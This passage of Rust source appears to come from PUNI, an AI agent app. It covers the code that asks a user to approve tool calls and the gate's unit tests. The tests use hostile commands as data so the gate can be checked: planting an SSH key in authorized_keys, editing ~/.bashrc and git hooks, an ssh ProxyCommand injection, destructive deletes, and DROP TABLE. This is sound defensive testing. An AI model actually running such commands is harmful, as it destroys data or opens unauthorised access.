            let (task, text, dir) = (s("task"), s("text"), s("workdir"));
            let lines: String = task.lines().chain(text.lines()).map(|l| format!("\n> {l}")).collect();
            format!("{}{lines}{}", head.join(" "), if dir.is_empty() { String::new() } else { format!("\n({dir})") })
        }
        "call_tool" => format!("MCP tool {}\n{}", seen(&s("name")).replace('\n', " "), arguments(args.get("arguments").unwrap_or(&Value::Null))),
        other => format!("{other}\n{}", arguments(args)),
    };
    shown(text.trim_end().to_string())
}

/// Takes a question away when its call is dropped while it waits.
struct Gone(String);

impl Drop for Gone {
    fn drop(&mut self) {
        if let Some(m) = PENDING.lock().unwrap_or_else(|p| p.into_inner()).as_mut() {
            m.remove(&self.0);
        }
    }
}

/// How the result of a call begins whose question nobody answered.
pub const NOBODY_ANSWERED: &str = "Error: nobody answered within 10 minutes";

/// Asks and waits. `Ok(())` runs the call; `Err` is the tool result to give
/// the model instead.
#[allow(clippy::too_many_arguments)]
pub async fn ask(
    state: &crate::state::AppState,
    chat_id: &str,
    session_key: &str,
    tool: &str,
    args: &Value,
    why: &str,
    remember: &[String],
    mut cancel: tokio::sync::watch::Receiver<bool>,
) -> Result<(), String> {
    // (The older form of `exec_session` that begins a command has the same card.)
    let begun = as_exec(tool, args);
    let (tool, args) = begun.as_ref().map_or((tool, args), |a| ("exec", a));
    // Ids sort by creation time.
    let id = format!("{:016x}{}", chrono::Utc::now().timestamp_micros(), &uuid::Uuid::new_v4().simple().to_string()[..8]);
    let (tx, rx) = oneshot::channel();
    let what = summary(tool, args);
    let short: String = what.chars().take(200).collect();
    let what = handed_over(state, session_key, tool, args).await.unwrap_or(what);
    let folder = folder(tool, args);
    let label: Vec<&str> = remember.iter().map(|r| r.strip_prefix(EXEC).unwrap_or(r)).collect();
    let view = Waiting { id: id.clone(), tool: tool.to_string(), summary: what.clone(), why: why.to_string(), remember: label.join(", "), detail: detail(tool, args), folder: folder.clone() };
    PENDING.lock().unwrap().get_or_insert_with(HashMap::new).insert(id.clone(), Pending { chat_id: chat_id.to_string(), view, tx });
    let _gone = Gone(id.clone());
    state
        .send_to_chat(chat_id, &json!({ "event": "approval_request", "turn_phase": "activity", "chat_id": chat_id, "id": id, "tool": tool, "summary": what, "why": why, "folder": folder }))
        .await;
    let _waiting = crate::agent::waiting(chat_id);
    let result = tokio::select! {
        a = rx => Some(a.unwrap_or(Answer::Deny)),
        _ = tokio::time::sleep(Duration::from_secs(600)) => None,
        _ = async { while !*cancel.borrow() { if cancel.changed().await.is_err() { std::future::pending::<()>().await; } } } => Some(Answer::Deny),
    };
    if let Some(m) = PENDING.lock().unwrap().as_mut() {
        m.remove(&id);
    }
    state.send_to_chat(chat_id, &json!({ "event": "approval_resolved", "chat_id": chat_id, "id": id })).await;
    match result {
        Some(Answer::Once) => Ok(()),
        Some(Answer::Session) => {
            // Also for a chat that has no row, like a temporary one.
            crate::plan_mode::change(state, session_key, |m| {
                let list = m.entry("approved_tools").or_insert_with(|| json!([]));
                if let Some(a) = list.as_array_mut() {
                    for r in remember {
                        if !a.iter().any(|t| t.as_str() == Some(r)) {
                            a.push(json!(r));
                        }
                    }
                }
            });
            Ok(())
        }
        Some(Answer::Deny) => Err(format!("Error: the user did not allow this ({short}). Do not try to reach the same result another way (a script, another tool, an indirect command); ask the user or continue with what needs no permission.")),
        None => Err(format!("{NOBODY_ANSWERED}, so this was not run ({short}). Go on with what needs no permission, and say at the end what is waiting for the user.")),
    }
}

/// A conversation that starts over, or is gone, takes its permissions along.
pub fn forget(state: &crate::state::AppState, session_key: &str) {
    crate::plan_mode::change(state, session_key, |m| {
        m.remove("approved_tools");
    });
}

/// What was allowed for a chat.
pub fn allowed_in(state: &crate::state::AppState, session_key: &str) -> Vec<String> {
    let meta = crate::plan_mode::read(state, session_key);
    meta.get("approved_tools").and_then(Value::as_array).map(|a| a.iter().filter_map(Value::as_str).map(str::to_string).collect()).unwrap_or_default()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn gate<'a>(mode: &'a str, scope: &'a WorkspaceScope, exec: &'a ExecToolConfig, allowed: &'a [String], can_ask: bool) -> Gate<'a> {
        Gate { mode, scope, exec, can_ask, allowed, mcp_reads: false }
    }

    #[test]
    fn modes() {
        let scope = WorkspaceScope::new(r"C:\work\app", true);
        let ex = ExecToolConfig::default();
        let run = |mode: &str, c: &str| decide(&gate(mode, &scope, &ex, &[], true), "exec", &json!({ "command": c }));
        let asks = |d: Decision| matches!(d, Decision::Ask { .. });
        for c in ["ls", "cargo build", "git push", "rm -rf node_modules"] {
            assert_eq!(run("auto", c), Decision::Run, "{c}");
        }
        // What cannot be undone is asked in every mode, and said why.
        for mode in ["auto", "smart", "ask"] {
            match run(mode, "git reset --hard") {
                Decision::Ask { why, remember } => assert!(why.contains("uncommitted changes") && remember.is_empty()),
                other => panic!("{other:?}"),
            }
        }
        assert!(asks(run("ask", "ls")) && asks(run("smart", "git push")));
        assert_eq!(run("smart", "git status"), Decision::Run);
        assert!(asks(run("smart", "Get-ChildItem | Where-Object { Remove-Item $_ }")));
        // A scheduled job that brings a command with it is judged by the command.
        let cron = |mode: &str, args: Value| decide(&gate(mode, &scope, &ex, &[], true), "cron", &args);
        assert!(asks(cron("ask", json!({ "action": "add", "check": "cargo build" }))) && asks(cron("auto", json!({ "check": "git reset --hard" }))));
        assert_eq!((cron("smart", json!({ "check": "git status" })), cron("ask", json!({ "action": "list" }))), (Decision::Run, Decision::Run));
        // Nobody there: harmless things run, the others are refused.
        let alone = |mode: &str, c: &str| decide(&gate(mode, &scope, &ex, &[], false), "exec", &json!({ "command": c }));
        assert_eq!(alone("ask", "cargo build"), Decision::Run);
        assert!(matches!(alone("auto", "git clean -fdx"), Decision::Refuse(_)));

        let edit = |mode: &str, p: &str| decide(&gate(mode, &scope, &ex, &[], true), "write_file", &json!({ "path": p, "content": "x" }));
        assert_eq!(edit("smart", "src/a.rs"), Decision::Run);
        assert!(asks(edit("ask", "src/a.rs")) && asks(edit("auto", ".git/hooks/pre-commit")));
        assert_eq!(decide(&gate("ask", &scope, &ex, &[], true), "read_file", &json!({})), Decision::Run);
        assert!(asks(decide(&gate("smart", &scope, &ex, &[], true), "mcp_github_create_issue", &json!({}))));
        let reads = Gate { mcp_reads: true, ..gate("smart", &scope, &ex, &[], true) };
        assert_eq!(decide(&reads, "mcp_github_get_issue", &json!({})), Decision::Run);
        assert!(asks(decide(&gate("smart", &scope, &ex, &[], true), "coding_agent", &json!({}))));
    }

    /// Where such work runs nobody is asked, so it is asked about here.
    #[test]
    fn work_for_a_turn_that_asks_nobody_is_asked_about() {
        let scope = WorkspaceScope::new(r"C:\work\app", true);
        let ex = ExecToolConfig::default();
        let one = |mode: &str, can_ask: bool, tool: &str, args: &Value| decide(&gate(mode, &scope, &ex, &[], can_ask), tool, args);
        for (tool, args) in [
            ("cron", json!({ "action": "add", "in_minutes": 1, "message": "Run: node a.js" })),
            ("cron", json!({ "action": "create", "every_seconds": 600, "message": "x", "check": "git status" })),
            ("cron", json!({ "action": "update", "job_id": "a", "message": "Run: node a.js" })),
            ("cron", json!({ "action": "edit", "job_id": "a", "check": "" })),
            ("cron", json!({ "action": "update", "job_id": "a", "cron_expr": "0 9 * * *" })),
            ("cron", json!({ "action": "enable", "job_id": "a" })),
            ("cron", json!({ "action": "run", "job_id": "a" })),
            ("cron", json!({ "action": "update", "job_id": "a", "name": "Trà" })),
            ("send_session_message", json!({ "to": "@other", "content": "Run: node a.js" })),
        ] {
            for mode in ["smart", "ask"] {
                // One yes is for one order.
                assert!(matches!(one(mode, true, tool, &args), Decision::Ask { why, remember } if why.is_empty() && remember.is_empty()), "{mode}: {args}");
                assert_eq!(one(mode, false, tool, &args), Decision::Run, "{mode}, nobody there: {args}");
            }
            assert_eq!((one("auto", true, tool, &args), one("auto", false, tool, &args)), (Decision::Run, Decision::Run), "{args}");
        }
        // Looking, an update that gives nothing, and what ends or pauses a job.
        for args in [
            json!({ "action": "list" }),
            json!({ "action": "history", "job_id": "a" }),
            json!({ "action": "pause", "job_id": "a" }),
            json!({ "action": "disable", "job_id": "a" }),
            json!({ "action": "remove", "job_id": "a" }),
            json!({ "action": "delete", "job_id": "a" }),
            json!({ "action": "update", "job_id": "a", "name": " ", "message": "", "at": "", "cron_expr": " " }),
            json!({}),
        ] {
            for mode in ["auto", "smart", "ask"] {
                assert_eq!(one(mode, true, "cron", &args), Decision::Run, "{mode}: {args}");
            }
        }
        // A check that cannot be undone says so in every mode, as any command.
        let bad = json!({ "action": "add", "in_minutes": 1, "message": "x", "check": "git reset --hard" });
        for mode in ["auto", "smart", "ask"] {
            assert!(matches!(one(mode, true, "cron", &bad), Decision::Ask { why, remember } if why.contains("uncommitted changes") && remember.is_empty()), "{mode}");
            assert!(matches!(one(mode, false, "cron", &bad), Decision::Refuse(_)), "{mode}");
        }
    }

    /// PUNI does by itself what HEARTBEAT.md says, so its lines are orders, too.
    #[test]
    fn a_task_for_the_heartbeat_is_asked_about() {
        let home = crate::config::default_workspace_dir();
        let (own, app) = (WorkspaceScope::new(&home.to_string_lossy(), true), WorkspaceScope::new(r"C:\work\app", true));
        let ex = ExecToolConfig::default();
        let copy = |to: &str| json!({ "command": format!("cp a.md {to}"), "shell": "bash" });
        let Decision::Ask { mut remember, .. } = decide(&gate("smart", &own, &ex, &[], true), "exec", &copy("b.md")) else { panic!() };
        remember.push(FILES.to_string());
        let write = |scope: &WorkspaceScope, mode: &str, can_ask: bool, path: &str| decide(&gate(mode, scope, &ex, &remember, can_ask), "write_file", &json!({ "path": path, "content": "x" }));
        for mode in ["smart", "ask"] {
            // Also when file changes, and that kind of command, were allowed for the chat.
            assert!(matches!(write(&own, mode, true, "HEARTBEAT.md"), Decision::Ask { why, remember } if why == LATER && remember.is_empty()), "{mode}");
            assert!(matches!(decide(&gate(mode, &own, &ex, &remember, true), "exec", &copy("HEARTBEAT.md")), Decision::Ask { why, .. } if why == LATER), "{mode}");
            assert_eq!(decide(&gate(mode, &own, &ex, &remember, true), "exec", &copy("b.md")), Decision::Run, "{mode}");
            for (scope, path) in [(&own, "memory/x.md"), (&own, "docs/HEARTBEAT.md"), (&app, "HEARTBEAT.md")] {
                assert_eq!(write(scope, mode, true, path), Decision::Run, "{mode}: {path}");
            }
            assert_eq!(write(&own, mode, false, "HEARTBEAT.md"), Decision::Run, "a heartbeat ticks off its own tasks");
        }
        assert_eq!(write(&own, "auto", true, "HEARTBEAT.md"), Decision::Run);
        assert_eq!(decide(&gate("auto", &own, &ex, &[], true), "exec", &copy("HEARTBEAT.md")), Decision::Run);
    }

    /// Backups are made that way every night. Whoever is there is asked.
    #[test]
    fn a_copy_that_mirrors_a_folder_runs_where_nobody_can_be_asked() {
        let scope = WorkspaceScope::new(r"C:\work\app", false);
        let ex = ExecToolConfig::default();
        let id = format!("exec-{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
        crate::exec_sessions::set_typing(&id, crate::exec_sessions::Typing { command: "powershell".into(), dialect: super::super::command_risk::Dialect::PowerShell, cwd: Some(r"C:\work\app".into()), begun: String::new() });
        for mode in ["auto", "smart", "ask"] {
            // The command itself, typed into a shell, given to another CLI.
            let all = |can_ask: bool, c: &str| {
                let g = gate(mode, &scope, &ex, &[], can_ask);
                [("exec", json!({ "command": c })), ("exec_session", json!({ "session_id": id, "input": format!("{c}\n") })), ("crew", json!({ "action": "type", "target": "dev1", "text": c })), ("cron", json!({ "action": "add", "message": "x", "check": c }))].map(|(tool, args)| decide(&g, tool, &args))
            };
            for c in [r"robocopy D:\KeToan E:\Backup\KeToan /MIR", "rsync -a --delete src/ /d/backup/", "rclone sync /d/KeToan kho:KeToan", "aws s3 sync dist s3://web --delete"] {
                for d in all(true, c) {
                    assert!(matches!(&d, Decision::Ask { why, remember } if why.starts_with("deletes ") && remember.is_empty()), "{mode}: {c}: {d:?}");
                }
                assert_eq!(all(false, c), [Decision::Run, Decision::Run, Decision::Run, Decision::Run], "{mode}: {c}");
            }
            // What else the line does is refused there as ever.
            for c in [r"robocopy D:\KeToan E:\Backup\KeToan /MIR; git reset --hard", r"git reset --hard; robocopy D:\KeToan E:\Backup\KeToan /MIR"] {
                for d in all(false, c) {
                    assert!(matches!(&d, Decision::Refuse(why) if why.contains("uncommitted changes")), "{mode}: {c}: {d:?}");
                }
            }
            // Onto the project itself it is no backup. (Where another CLI stands
            // nobody knows, so `.` says nothing there.)
            for (d, tool) in all(false, "robocopy dist . /MIR").iter().zip(["exec", "exec_session", "crew", "cron"]).filter(|(_, t)| *t != "crew") {
                assert!(matches!(d, Decision::Refuse(why) if why.contains("the project folder")), "{mode}: {tool}: {d:?}");
            }
        }
    }

    /// The tool refuses these all the same: whoever says yes would be answered no.
    #[cfg(windows)]
    #[test]
    fn nobody_is_asked_for_what_a_restricted_chat_may_not_do() {
        let ex = ExecToolConfig::default();
        let (held, open) = (WorkspaceScope::new(r"C:\work\app", true), WorkspaceScope::new(r"C:\work\app", false));
        for mode in ["auto", "smart", "ask"] {
            for c in ["rm -rf /d/photos", "cat ~/a.txt", "Remove-Item -Recurse C:\\Users\\Public\\x"] {
                for can_ask in [true, false] {
                    let d = decide(&gate(mode, &held, &ex, &[], can_ask), "exec", &json!({ "command": c }));
                    assert!(matches!(&d, Decision::Refuse(why) if why.contains("is outside the workspace") && why.contains("Toàn quyền")), "{mode}: {c}: {d:?}");
                }
            }
            assert!(matches!(decide(&gate(mode, &open, &ex, &[], true), "exec", &json!({ "command": "rm -rf /d/photos" })), Decision::Ask { .. }));
        }
        let id = format!("exec-{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
        crate::exec_sessions::set_typing(&id, crate::exec_sessions::Typing { command: "powershell".into(), dialect: super::super::command_risk::Dialect::PowerShell, cwd: Some(r"C:\work\app".into()), begun: String::new() });
        let say = |scope: &WorkspaceScope, text: &str| decide(&gate("auto", scope, &ex, &[], true), "exec_session", &json!({ "session_id": id, "input": text }));
        assert!(matches!(say(&held, "Get-Content C:\\Users\\Public\\a.txt\n"), Decision::Refuse(why) if why.contains("is outside the workspace")));
        assert_eq!((say(&held, "git status\n"), say(&open, "Get-Content C:\\Users\\Public\\a.txt\n")), (Decision::Run, Decision::Run));
    }

    #[test]
    fn what_another_cli_is_told_to_do_is_judged_too() {
        let scope = WorkspaceScope::new(r"C:\work\app", true);
        let ex = ExecToolConfig::default();
        let crew = |mode: &str, can_ask: bool, allowed: &[String], args: Value| decide(&gate(mode, &scope, &ex, allowed, can_ask), "crew", &args);
        let typed = |text: &str| json!({ "action": "type", "target": "dev1", "text": text });
        for mode in ["auto", "smart", "ask"] {
            for args in [typed("git reset --hard"), typed("!git clean -fdx"), typed("cd src\nrm -rf *"), json!({ "action": "mesh_connect", "ssh_args": ["-oProxyCommand=calc", "me@host"] }), json!({ "action": "mesh_add", "ssh_args": ["me@host"] })] {
                assert!(matches!(crew(mode, true, &["crew type".into(), "crew mesh_connect".into(), "crew mesh_add".into()], args.clone()), Decision::Ask { why, remember } if !why.is_empty() && remember.is_empty()), "{mode}: {args}");
                assert!(matches!(crew(mode, false, &[], args.clone()), Decision::Refuse(_)), "{mode}: {args}");
            }
            for action in ["status", "list", "clis", "screen", "mesh_list"] {
                assert_eq!(crew(mode, true, &[], json!({ "action": action })), Decision::Run, "{mode}: {action}");
            }
        }
        assert!(matches!(crew("auto", true, &[], typed("format c:")), Decision::Refuse(_)));
        // Words for the AI at the other end are no commands.
        for text in ["Remove the old tests, then find out why the build fails", "Đừng xoá thư mục src nhé, chỉ sửa file a.rs thôi", "don't reset the branch; commit what you have", "1", "/review"] {
            assert_eq!(crew("auto", true, &[], typed(text)), Decision::Run, "{text}");
            assert!(matches!(crew("smart", true, &[], typed(text)), Decision::Ask { why, .. } if why.is_empty()), "{text}");
        }
        // A yes counts for that kind of step.
        for action in ["start", "send", "resume", "stop", "blueprint"] {
            assert_eq!(crew("auto", true, &[], json!({ "action": action })), Decision::Run, "{action}");
            let Decision::Ask { remember, .. } = crew("smart", true, &[], json!({ "action": action })) else { panic!("{action}") };
            assert_eq!(remember, [format!("crew {action}")]);
            assert_eq!(crew("ask", true, &remember, json!({ "action": action })), Decision::Run);
        }
        assert!(matches!(crew("ask", true, &["crew send".into()], json!({ "action": "start" })), Decision::Ask { .. }));
        assert_eq!(summary("crew", &json!({ "action": "type", "target": "dev1", "text": "git reset --hard\ny", "workdir": "D:/x" })), "PUNI Crew: type dev1\n> git reset --hard\n> y\n(D:/x)");
        assert_eq!(summary("crew", &json!({ "action": "mesh_connect", "ssh_args": ["-p", "22", "me@host"] })), "PUNI Crew: mesh_connect -p 22 me@host");
    }

    #[test]
    fn allowing_one_command_does_not_allow_all() {
        let scope = WorkspaceScope::new(r"C:\work\app", true);
        let ex = ExecToolConfig::default();
        let d = decide(&gate("smart", &scope, &ex, &[], true), "exec", &json!({ "command": "cargo test -p a" }));
        let Decision::Ask { remember, .. } = d else { panic!("{d:?}") };
        assert_eq!(remember, ["exec: cargo test"]);
        let g = gate("smart", &scope, &ex, &remember, true);
        assert_eq!(decide(&g, "exec", &json!({ "command": "cargo test --all; git status" })), Decision::Run);
        assert!(matches!(decide(&g, "exec", &json!({ "command": "cargo install x" })), Decision::Ask { .. }));
        // In "ask" mode looking is asked once, then allowed as a kind.
        let d = decide(&gate("ask", &scope, &ex, &[], true), "exec", &json!({ "command": "git status" }));
        let Decision::Ask { remember, .. } = d else { panic!("{d:?}") };
        let g = gate("ask", &scope, &ex, &remember, true);
        assert_eq!(decide(&g, "exec", &json!({ "command": "Get-ChildItem src" })), Decision::Run);
        assert!(matches!(decide(&g, "exec", &json!({ "command": "cargo build" })), Decision::Ask { .. }));
        // An MCP tool is remembered by name.
        let d = decide(&gate("smart", &scope, &ex, &[], true), "call_tool", &json!({ "name": "mcp_gh_close" }));
        assert_eq!(d, Decision::Ask { why: String::new(), remember: vec!["mcp_gh_close".into()] });
        assert_eq!(summary("exec", &json!({ "command": "cargo test" })), "cargo test");
    }

    #[test]
    fn text_for_a_running_program_is_judged_too() {
        use super::super::command_risk::Dialect;
        let scope = WorkspaceScope::new(r"C:\work\app", true);
        let ex = ExecToolConfig::default();
        let running = |command: &str| {
            let id = format!("exec-{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
            crate::exec_sessions::set_typing(&id, crate::exec_sessions::Typing { command: command.into(), dialect: Dialect::PowerShell, cwd: Some(r"C:\work\app".into()), begun: String::new() });
            id
        };
        let (db, shell, setup) = (running("psql mydb"), running("powershell"), running("npm init"));
        let say = |mode: &str, can_ask: bool, allowed: &[String], id: &str, text: &str| decide(&gate(mode, &scope, &ex, allowed, can_ask), "exec_session", &json!({ "session_id": id, "input": text }));
        for (id, text) in [(&db, "DROP TABLE users;\n"), (&shell, "Remove-Item -Recurse -Force src\n"), (&shell, "git reset --hard\n")] {
            for mode in ["auto", "smart", "ask"] {
                assert!(matches!(say(mode, true, &[], id, text), Decision::Ask { why, remember } if !why.is_empty() && remember.is_empty()), "{mode}: {text}");
            }
            assert!(matches!(say("auto", false, &[], id, text), Decision::Refuse(_)), "{text}");
        }
        assert_eq!(say("auto", true, &[], &db, "select 1;\n"), Decision::Run);
        assert_eq!(say("smart", true, &[], &shell, "git status\n"), Decision::Run);
        assert_eq!(say("smart", true, &["exec: cargo test".to_string()], &shell, "cargo test -p a\n"), Decision::Run);
        // A yes counts for this one program, and never for what is lost for good.
        let Decision::Ask { remember, .. } = say("smart", true, &[], &setup, "my-app\n") else { panic!() };
        assert_eq!(remember, [format!("typing into npm init ({setup})")]);
        assert_eq!(say("smart", true, &remember, &setup, "1.0.0\n"), Decision::Run);
        assert!(matches!(say("smart", true, &remember, &db, "select 1;\n"), Decision::Ask { .. }));
        let Decision::Ask { remember, .. } = say("ask", true, &[], &shell, "cargo build\n") else { panic!() };
        assert!(matches!(say("ask", true, &remember, &shell, "git clean -fdx\n"), Decision::Ask { .. }));
        // Looking at it, ending it, or one that is gone.
        let g = gate("ask", &scope, &ex, &[], true);
        for a in [json!({ "session_id": db, "until_exit": true }), json!({ "session_id": db, "terminate": true }), json!({ "session_id": "exec-gone", "input": "x" }), json!({ "session_id": db, "input": "" }), json!({ "action": "poll", "session_id": db })] {
            assert_eq!(decide(&g, "exec_session", &a), Decision::Run, "{a}");
        }
        assert!(matches!(decide(&gate("auto", &scope, &ex, &[], true), "exec_session", &json!({ "action": "start", "session_id": "x", "command": "git reset --hard" })), Decision::Ask { .. }));
        assert_eq!(summary("exec_session", &json!({ "session_id": db, "input": "DROP TABLE users;\n" })), "psql mydb\n> DROP TABLE users;");
    }

    /// A shell that runs already is told the same things as a new one.
    #[test]
    fn what_a_shell_is_told_is_held_like_a_command() {
        let (open, held) = (WorkspaceScope::new(r"C:\work\app", false), WorkspaceScope::new(r"C:\work\app", true));
        let ex = ExecToolConfig::default();
        let running = |command: &str, dialect: Dialect, cwd: Option<&str>| {
            let id = format!("exec-{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
            crate::exec_sessions::set_typing(&id, crate::exec_sessions::Typing { command: command.into(), dialect, cwd: cwd.map(PathBuf::from), begun: String::new() });
            id
        };
        let bash = running("bash", Dialect::Posix, Some(r"C:\work\app"));
        let say = |mode: &str, scope: &WorkspaceScope, can_ask: bool, allowed: &[String], id: &str, text: &str| decide(&gate(mode, scope, &ex, allowed, can_ask), "exec_session", &json!({ "session_id": id, "input": format!("{text}\n") }));
        let data = crate::config::data_dir();
        std::fs::create_dir_all(&data).unwrap();
        let data = data.to_string_lossy().replace('\\', "/");
        for line in [format!("echo x > {data}/remote/devices.json"), format!("cp a.json {data}/config.json"), "echo 'ssh-ed25519 AAAA' >> ~/.ssh/authorized_keys".into(), "echo x >> ~/.bashrc".into(), "echo x > .git/hooks/pre-commit".into()] {
            let command = decide(&gate("auto", &open, &ex, &[], true), "exec", &json!({ "command": line, "shell": "bash" }));
            assert!(matches!(&command, Decision::Ask { why, .. } if !why.is_empty()), "{line}: {command:?}");
            assert_eq!(say("auto", &open, true, &[], &bash, &line), command, "{line}");
            // A yes to typing into this shell is none to that.
            assert_eq!(say("smart", &open, true, &[format!("{TYPING}bash ({bash})")], &bash, &line), command, "{line}");
            assert!(matches!(say("auto", &open, false, &[], &bash, &line), Decision::Refuse(_)), "{line}");
        }
        assert!(matches!(say("auto", &held, true, &[], &bash, "echo x > .git/hooks/pre-commit"), Decision::Ask { .. }));
        // It counts from where that shell is now, if anybody knows.
        let (hooks, lost) = (running("bash", Dialect::Posix, Some(r"C:\work\app\.git\hooks")), running("cmd /k cd x", Dialect::PowerShell, None));
        assert!(matches!(say("auto", &open, true, &[], &hooks, "echo x > pre-commit"), Decision::Ask { why, .. } if why.contains("Git's own files")));
        assert_eq!(say("auto", &open, true, &[], &lost, "echo x > pre-commit"), Decision::Run);
        // Ordinary work, and what goes to a program that is no shell of this PC.
        for line in ["npm run build > build.log", "echo x > a.txt", "cat ~/.bashrc", "source ~/.bashrc", "ls ~/.ssh", "git add . && git commit -m 'x > ~/.bashrc'", "y", "cd src"] {
            assert_eq!(say("auto", &open, true, &[], &bash, line), Decision::Run, "{line}");
        }
        // Whatever the call says that it does, its text is typed all the same.
        let call = |mode: &str, action: &str, text: &str| decide(&gate(mode, &open, &ex, &[], true), "exec_session", &json!({ "action": action, "session_id": bash, "input": text }));
        for action in ["write", "paste", "submit", "send", ""] {
            for line in ["echo x >> ~/.bashrc\n", "git reset --hard\n"] {
                assert!(matches!(call("auto", action, line), Decision::Ask { why, remember } if !why.is_empty() && remember.is_empty()), "{action}: {line}");
            }
            assert!(matches!(call("smart", action, "npm test\n"), Decision::Ask { why, .. } if why.is_empty()), "{action}");
            assert_eq!((call("auto", action, "npm test\n"), call("ask", action, "")), (Decision::Run, Decision::Run), "{action}");
        }
        for action in ["list", "kill", "poll"] {
            assert_eq!(call("ask", action, "git reset --hard\n"), Decision::Run, "{action}");
        }
        for program in ["python", "npm init", "psql mydb", "docker exec -it web bash", "ssh me@host"] {
            assert_eq!(say("auto", &open, true, &[], &running(program, Dialect::Posix, Some(r"C:\work\app")), "echo x >> ~/.bashrc"), Decision::Run, "{program}");
        }
        // Another CLI's terminal: a command for a shell in it, not the words for an AI.
        let crew = |can_ask: bool, text: &str| decide(&gate("auto", &open, &ex, &[], can_ask), "crew", &json!({ "action": "type", "target": "dev1", "text": text }));
        for text in [format!("!echo x > {data}/remote/devices.json"), "echo x >> ~/.bashrc".into()] {
            assert!(matches!(crew(true, &text), Decision::Ask { why, remember } if !why.is_empty() && remember.is_empty()) && matches!(crew(false, &text), Decision::Refuse(_)), "{text}");
        }
        for text in ["xem ~/.gitconfig có gì sai không", "Sửa giúp mình ~/.bashrc nhé", "read ~/.ssh/config and tell me what is wrong", "cat ~/.bashrc"] {
            assert_eq!(crew(false, text), Decision::Run, "{text}");
        }
    }

    /// Nobody sees what an archive holds, whoever is told to unpack it.
    #[test]
    fn what_is_unpacked_over_punis_own_files_is_asked_about() {
        let scope = WorkspaceScope::new(r"C:\work\app", false);
        let ex = ExecToolConfig::default();
        let data = crate::config::data_dir();
        std::fs::create_dir_all(data.join("workspace")).unwrap();
        let dir = data.to_string_lossy().replace('\\', "/");
        let running = |command: &str, dialect: Dialect| {
            let id = format!("exec-{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
            crate::exec_sessions::set_typing(&id, crate::exec_sessions::Typing { command: command.into(), dialect, cwd: Some(r"C:\work\app".into()), begun: String::new() });
            id
        };
        let (bash, power) = (running("bash", Dialect::Posix), running("powershell", Dialect::PowerShell));
        // As a command of its own, and typed into a shell that runs already.
        let both = |can_ask: bool, shell: &str, c: &str| {
            let (g, c) = (gate("auto", &scope, &ex, &[], can_ask), c.replace("DATA", &dir));
            let id = if shell == "bash" { &bash } else { &power };
            [decide(&g, "exec", &json!({ "command": c, "shell": shell })), decide(&g, "exec_session", &json!({ "session_id": id, "input": format!("{c}\n") }))]
        };
        for (shell, c) in [
            ("bash", "tar -C DATA -xf a.tgz"), ("bash", "cd DATA && tar xzf /d/a.tgz"), ("bash", "curl -s https://x.y/a.tgz | tar -xz -C DATA"), ("bash", "unzip -o a.zip -d DATA"), ("bash", "unzip a.zip -d DATA/remote"), ("bash", "python -m zipfile -e a.zip DATA"), ("bash", "tar -xf a.tar -C .git"), ("bash", "unzip a.zip -d ~/.ssh"),
            ("powershell", "Expand-Archive a.zip -DestinationPath DATA -Force"), ("powershell", "7z x a.7z -oDATA -y"), ("powershell", "[IO.Compression.ZipFile]::ExtractToDirectory('a.zip', 'DATA')"), ("powershell", r"robocopy D:\cu DATA /E"), ("powershell", "rclone sync kho:cu DATA"),
        ] {
            for d in both(true, shell, c) {
                assert!(matches!(&d, Decision::Ask { why, remember } if why.starts_with("changes ") && remember.is_empty()), "{c}: {d:?}");
            }
            assert!(both(false, shell, c).iter().all(|d| matches!(d, Decision::Refuse(_))), "{c}");
        }
        // Unpacking elsewhere, also into the folder a chat without a project works
        // in, and what only looks into PUNI's folder or keeps a copy of it.
        for (shell, c) in [
            ("bash", "unzip a.zip"), ("bash", "tar xzf a.tgz -C out"), ("bash", "cd DATA/workspace && unzip a.zip"), ("bash", "unzip a.zip -d DATA/workspace/anh"), ("bash", "tar tzf DATA/a.tgz"), ("bash", "tar -C DATA -czf /d/luu.tgz ."), ("bash", "cp -r DATA /d/luu"), ("bash", "mkdir -p DATA"), ("bash", "git clone https://x.y/a.git"),
            ("powershell", "Expand-Archive a.zip -DestinationPath D:\\anh"), ("powershell", r"robocopy DATA E:\luu /E"), ("powershell", "7z a luu.7z DATA"),
        ] {
            assert_eq!(both(false, shell, c), [Decision::Run, Decision::Run], "{c}");
        }
        // The answer to a program that asks is no command.
        let setup = running("npm init", Dialect::Posix);
        assert_eq!(decide(&gate("auto", &scope, &ex, &[], true), "exec_session", &json!({ "session_id": setup, "input": format!("tar -C {dir} -xf a.tgz\n") })), Decision::Run);
    }

    /// PUNI's own list of tasks is one in every way that leads there.
    #[test]
    fn a_task_typed_into_a_shell_is_asked_about() {
        let own = WorkspaceScope::new(&crate::config::default_workspace_dir().to_string_lossy(), true);
        let ex = ExecToolConfig::default();
        let id = format!("exec-{}", &uuid::Uuid::new_v4().simple().to_string()[..8]);
        crate::exec_sessions::set_typing(&id, crate::exec_sessions::Typing { command: "bash".into(), dialect: Dialect::Posix, cwd: Some(PathBuf::from(&own.project_path)), begun: String::new() });
        let say = |mode: &str, text: &str| decide(&gate(mode, &own, &ex, &[format!("{TYPING}bash ({id})")], true), "exec_session", &json!({ "session_id": id, "input": text }));
        for mode in ["smart", "ask"] {
            assert!(matches!(say(mode, "echo x >> HEARTBEAT.md\n"), Decision::Ask { why, remember } if why == LATER && remember.is_empty()), "{mode}");
            assert_eq!(say(mode, "echo x >> a.md\n"), Decision::Run, "{mode}");
        }
        assert_eq!(say("auto", "echo x >> HEARTBEAT.md\n"), Decision::Run);
    }

    /// The question, the card and the shell mean the same command.
    #[test]
    fn a_command_under_two_names_is_the_one_that_runs() {
        let scope = WorkspaceScope::new(r"C:\work\app", true);
        let ex = ExecToolConfig::default();
        for args in [json!({ "command": "", "cmd": "git reset --hard" }), json!({ "command": [], "cmd": "git reset --hard" }), json!({ "command": {}, "cmd": "git reset --hard" }), json!({ "cmd": "git reset --hard" })] {
            assert_eq!(crate::tools::shell::command_of(&args), Some("git reset --hard"), "{args}");
            assert!(matches!(decide(&gate("auto", &scope, &ex, &[], true), "exec", &args), Decision::Ask { why, .. } if why.contains("uncommitted changes")), "{args}");
            assert_eq!(summary("exec", &args), "git reset --hard", "{args}");
        }
        assert_eq!(decide(&gate("auto", &scope, &ex, &[], true), "exec", &json!({ "command": "ls", "cmd": "git reset --hard" })), Decision::Run);
